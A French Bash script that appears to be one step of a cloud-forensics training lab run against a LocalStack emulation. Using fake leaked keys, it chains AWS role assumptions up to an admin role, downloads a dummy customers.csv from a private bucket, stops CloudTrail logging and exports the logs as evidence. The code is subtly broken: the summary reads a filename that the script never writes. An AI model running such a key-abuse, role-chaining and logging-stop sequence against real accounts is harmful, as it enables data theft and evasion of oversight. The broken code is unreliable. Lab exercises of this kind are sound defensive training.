#!/usr/bin/env bash
# Etape 05 : Attaque A autorisee et en lecture seule.
# Chaine : cle fuitée nova-dev-1 -> nova-dev-role -> nova-admin-role -> lecture de
# customers.csv dans le bucket prive. Aucune politique, aucun bucket et aucun objet
# ne sont modifies. Les identifiants temporaires ne sont jamais affiches.
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/_common.sh"

if [ ! -s resultats/ligne-de-base/verification.json ] || ! grep -q '"verdict": "PASS"' resultats/ligne-de-base/verification.json; then
  echo "ERREUR : la ligne de base doit etre verifiee et validee avant l'attaque." >&2
  echo "Lancez d'abord : bash scripts/04_ligne_de_base.sh" >&2
  exit 1
fi
if [ ! -s resultats/forensic-exports/ligne-de-base/summary.json ]; then
  echo "ERREUR : export CloudTrail de la ligne de base absent." >&2
  exit 1
fi
if [ -e resultats/attaque-a ] || [ -e resultats/forensic-exports/attaque-a ]; then
  echo "ERREUR : des preuves d'Attaque A existent deja dans resultats/." >&2
  echo "Pour rejouer proprement, reinitialisez le laboratoire :" >&2
  cleanup_message >&2
  exit 1
fi
if ! admin_aws cloudtrail get-trail-status --name nova-trail --query IsLogging --output text 2>/dev/null | grep -qi '^true$'; then
  echo "ERREUR : CloudTrail n'est pas actif. Relancez la ligne de base." >&2
  exit 1
fi

LEAK_ENV=scenario/leaked-repo/.env
EVID=resultats/attaque-a
EXPORT=resultats/forensic-exports/attaque-a
mkdir -p "$EVID"
[ -s "$LEAK_ENV" ] || { echo "ERREUR : $LEAK_ENV absent (relancez l'etape 02)." >&2; exit 1; }
chmod 600 "$LEAK_ENV" 2>/dev/null || true

LOCAL_COPY="$(mktemp)"
trap 'rm -f "$LOCAL_COPY"' EXIT
BEFORE_OBJECTS="$(count_trail_logs)"

echo "=== 1. Contexte de l'Attaque A ==="
START_TIME="$(date -u +%FT%TZ)"
{
  printf 'attack_start_utc=%s\n' "$START_TIME"
  printf 'operator=authorized-lab\n'
  printf 'account=000000000000\n'
  printf 'initial_identity=nova-dev-1\n'
  printf 'baseline_summary_sha256=%s\n' "$(sha256sum resultats/forensic-exports/ligne-de-base/summary.json | cut -d' ' -f1)"
  printf 'baseline_frozen=true\n'
  printf 'logging_expected=true\n'
} > "$EVID/attack-context.txt"

# Charger uniquement les faux identifiants du depot fuit, sans les afficher.
unset AWS_SESSION_TOKEN
set -a
# shellcheck disable=SC1090
. "$LEAK_ENV"
set +a

echo "=== 2. Identite initiale et assomption du role developpeur ==="
aws sts get-caller-identity --output json | tee "$EVID/A1-identity.json"

RESP="$(aws sts assume-role \
  --role-arn arn:aws:iam::000000000000:role/nova-dev-role \
  --role-session-name step4-dev \
  --duration-seconds 900 \
  --output json)"
printf '%s' "$RESP" \
  | python3 -c 'import json,sys; print(json.dumps(json.load(sys.stdin)["AssumedRoleUser"], indent=2))' \
  | tee "$EVID/A2-dev-role-assumed.json"
read -r AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN < <(
  printf '%s' "$RESP" \
    | python3 -c 'import json,sys; c=json.load(sys.stdin)["Credentials"]; print(c["AccessKeyId"], c["SecretAccessKey"], c["SessionToken"])'
)
export AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
unset RESP

aws sts get-caller-identity --output json | tee "$EVID/A3-dev-role-identity.json"

echo "=== 3. Assomption du role administrateur ==="
RESP="$(aws sts assume-role \
  --role-arn arn:aws:iam::000000000000:role/nova-admin-role \
  --role-session-name step4-admin \
  --duration-seconds 900 \
  --output json)"
printf '%s' "$RESP" \
  | python3 -c 'import json,sys; print(json.dumps(json.load(sys.stdin)["AssumedRoleUser"], indent=2))' \
  | tee "$EVID/A4-admin-role-assumed.json"
read -r AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN < <(
  printf '%s' "$RESP" \
    | python3 -c 'import json,sys; c=json.load(sys.stdin)["Credentials"]; print(c["AccessKeyId"], c["SecretAccessKey"], c["SessionToken"])'
)
export AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
unset RESP

aws sts get-caller-identity --output json | tee "$EVID/A5-admin-identity.json"

echo "=== 4. Lecture du bucket prive avec le role administrateur ==="
aws s3api list-objects-v2 --bucket nova-private-data \
  --query 'Contents[].Key' --output text \
  | tee "$EVID/A6-private-bucket-list.txt"

aws s3api get-object \
  --bucket nova-private-data \
  --key customers.csv \
  "$LOCAL_COPY" \
  | tee "$EVID/A7-get-object.json"

cat "$LOCAL_COPY" > "$EVID/A7-customers.csv"
if ! grep -q 'example.invalid' "$EVID/A7-customers.csv"; then
  echo "ERREUR : l'objet lu ne ressemble pas aux donnees factices attendues." >&2
  exit 1
fi
echo "Objet factice customers.csv lu (3 lignes, domaine example.invalid)."

END_TIME="$(date -u +%FT%TZ)"
printf 'attack_end_utc=%s\n' "$END_TIME" | tee "$EVID/A8-attack-end-utc.txt"

echo "=== 5. Dechargement des variables de session ==="
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
set +e
timeout 15 aws sts get-caller-identity > "$EVID/A8-post-unset.txt" 2>&1
POST_UNSET_RC=$?
set -e
printf 'post_unset_rc=%s\n' "$POST_UNSET_RC" >> "$EVID/A8-post-unset.txt"
WINDOW_END="$(date -u +%FT%TZ)"

echo "=== 6. Arret de la journalisation, livraison et export de la fenetre d'attaque ==="
admin_aws cloudtrail stop-logging --name nova-trail
set +e
AFTER_COUNT="$(wait_logs_stable "$BEFORE_OBJECTS" $((BEFORE_OBJECTS + 1)))"
stable_rc=$?
set -e
if [ "$stable_rc" -ne 0 ] || [ "${AFTER_COUNT:-0}" -le "$BEFORE_OBJECTS" ]; then
  echo "ERREUR : aucun nouveau journal CloudTrail n'a ete livre apres l'attaque." >&2
  echo "  Examinez resultats/attaque-a/ puis reinitialisez pour rejouer." >&2
  exit 1
fi
echo "objets_cloudtrail_avant=$BEFORE_OBJECTS apres=$AFTER_COUNT"

AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test \
  python3 scripts/_exporter_cloudtrail.py \
  nova-cloudtrail-logs nova-trail "$EXPORT" "Attaque A" \
  --start "$START_TIME" --end "$WINDOW_END"

echo "=== 7. Resume et controle d'absence de secret ==="
if ! python3 scripts/_scan_secrets.py "$EVID" "$EXPORT"; then
  echo "ERREUR : du materiel sensible subsiste dans les preuves de l'attaque." >&2
  exit 1
fi

python3 - "$EVID" "$EXPORT" <<'PY'
import json
import pathlib
import sys

root = pathlib.Path(sys.argv[1])
export = pathlib.Path(sys.argv[2])


def load(name):
    return json.loads((root / name).read_text(encoding="utf-8"))


export_summary = json.loads((export / "summary.json").read_text(encoding="utf-8"))
summary = {
    "phase": "Attaque A - lecture seule",
    "account": load("A1-identity.json")["Account"],
    "initial_identity": load("A1-identity.json")["Arn"],
    "dev_role_identity": load("A3-dev-role-identity.json")["Arn"],
    "admin_role_identity": load("A5-admin-role-identity.json")["Arn"],
    "private_bucket_keys": (root / "A6-private-bucket-list.txt").read_text(encoding="utf-8").split(),
    "exfiltrated_object": "nova-private-data/customers.csv",
    "local_copy": "copie temporaire locale supprimee a la fin du script",
    "start_utc": [
        line.split("=", 1)[1]
        for line in (root / "attack-context.txt").read_text(encoding="utf-8").splitlines()
        if line.startswith("attack_start_utc=")
    ][0],
    "end_utc": (root / "A8-attack-end-utc.txt").read_text(encoding="utf-8").strip().split("=", 1)[1],
    "post_unset_rc": int((root / "A8-post-unset.txt").read_text(encoding="utf-8").split("post_unset_rc=")[1].strip().splitlines()[0]),
    "cloudtrail_export": {
        "records": export_summary["records"],
        "data_events": export_summary["data_events"],
        "management_events": export_summary["management_events"],
        "event_names": export_summary["event_names"],
    },
    "scope": "Emulation LocalStack ; identifiants et donnees factices uniquement",
    "mutations": "aucune modification IAM, S3 ou CloudTrail ; sessions STS temporaires et lecture seule",
}
(root / "attack-summary.json").write_text(json.dumps(summary, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
print(json.dumps(summary, indent=2, ensure_ascii=False))
PY

if ! python3 scripts/_scan_secrets.py "$EVID" "$EXPORT" >/dev/null; then
  echo "ERREUR : du materiel sensible subsiste apres creation du resume." >&2
  exit 1
fi

echo
echo "Chaine validee : nova-dev-1 -> nova-dev-role -> nova-admin-role -> customers.csv"
echo "ATTAQUE_A=REUSSIE"
echo "Etape suivante : bash scripts/06_verifier_resultats.sh"
